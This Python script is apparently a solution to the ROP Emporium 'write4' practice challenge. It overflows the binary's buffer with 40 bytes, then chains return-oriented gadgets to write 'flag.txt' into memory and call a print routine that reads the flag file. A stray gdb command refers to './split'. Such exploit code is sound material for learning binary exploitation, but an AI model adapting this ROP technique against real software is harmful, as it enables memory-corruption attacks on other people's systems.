import subprocess

proc = subprocess.Popen(['./write4'], stdin=subprocess.PIPE, stdout=subprocess.PIPE)
print(proc.stdout.read1().decode())

print(f'sudo gdb ./split --ex \'attach {proc.pid}\' --ex \'b *0x400690\' --ex \'layout asm\' --ex \'layout regs\' --ex \'b *0x400620\'')
input("t:")

def long(v):
    return v.to_bytes(length=8, byteorder='little')

def call_3_arg(address, arg1, arg2, arg3):
    # pop rdi ; pop rsi ; pop rdx ; ret
    call_payload = long(0x40093c)
    call_payload += long(arg1) # RDI
    call_payload += long(arg2) # RSI
    call_payload += long(arg3) # RDX

    # pop rbp ; ret
    call_payload += long(0x4007c8)
    call_payload += long(address)

    #0x0400b5b : jmp qword ptr [rbp]
    call_payload += long(0x0400b5b) 
    return call_payload

# /bin/cat flag.txt
def get_write_8_bytes(target, data):
    write_payload = long(0x400690)  # pop r14 ; pop r15 ; ret 
    write_payload += long(target)
    write_payload += data
    write_payload += long(0x400628) # mov qword ptr [r14], r15 ; ret 
    return write_payload

payload = b'A' * 40
# 0x601038 -> string write address
payload += get_write_8_bytes(0x601038, b'flag.txt')

# pop rdi ret
payload += long(0x400693)
payload += long(0x601038)

# pop rbp ; ret
payload += long(0x400588)
payload += long(0x601020)
payload += long(0x4007d3)

proc.stdin.write(payload)
proc.stdin.flush()

for line in proc.stdout:
    print(line.decode())

status = proc.wait()
proc.stdin.close()

print(status)

